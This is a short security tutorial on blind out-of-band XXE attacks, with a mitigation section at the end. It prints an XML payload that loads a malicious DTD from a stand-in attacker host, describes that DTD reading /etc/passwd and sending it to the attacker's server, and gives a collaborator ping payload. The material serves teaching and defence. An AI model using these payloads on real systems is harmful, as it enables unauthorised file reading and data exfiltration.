# Out-of-Band OOB XXE Extraction

If the server has no reflection AND no verbose error messages, you must use Out-of-Band (OOB) techniques. You have to force the server to read the file and physically mail the contents to a server you control.

**The Exploit (OOB with Parameter Entities):**
Standard entities (`&name;`) can only be used inside the XML data. To perform complex OOB data exfiltration, hackers use "Parameter Entities" (`%name;`), which can be used *inside the DTD itself* to build dynamic payloads.

1. The hacker hosts a malicious DTD file on their own server (`http://hacker.com/evil.dtd`).
2. The hacker sends a tiny XML payload to the victim:
   ```xml
   <!DOCTYPE foo [ <!ENTITY % load SYSTEM "http://hacker.com/evil.dtd"> %load; ]>
   ```
3. The victim server fetches and executes `evil.dtd`.
4. Inside `evil.dtd`, the hacker wrote complex instructions:
   "First, read `/etc/passwd` and save it to a variable. Second, take that variable, attach it to a URL, and make an HTTP request to `http://hacker.com/log?file=[CONTENTS]`."
5. The victim server obeys. It reads the file and makes an HTTP request to the hacker's server, delivering the file contents in the URL path.

**Where to Look (Golden Points):**
*   **The Ping Test:** Always start Blind XXE testing by injecting `<!ENTITY % ping SYSTEM "http://your-burp-collaborator.com"> %ping;`. If your collaborator server receives an HTTP request, the target is vulnerable. You then escalate to full OOB exfiltration using malicious external DTDs.

<br>

# Prevention / Mitigation
*   **Disable External Entities:** This is the silver bullet. Configure your XML parser to explicitly refuse to resolve external entities. (e.g., set `external-general-entities` to false).
*   **Disable DTDs Entirely:** If your application does not require custom XML definitions, disable the processing of Document Type Definitions (DTDs) completely to neutralize all variants of the attack.
*   **Use JSON:** Where possible, migrate modern APIs away from XML entirely and use JSON, as JSON parsers do not natively support dangerous features like entity resolution.
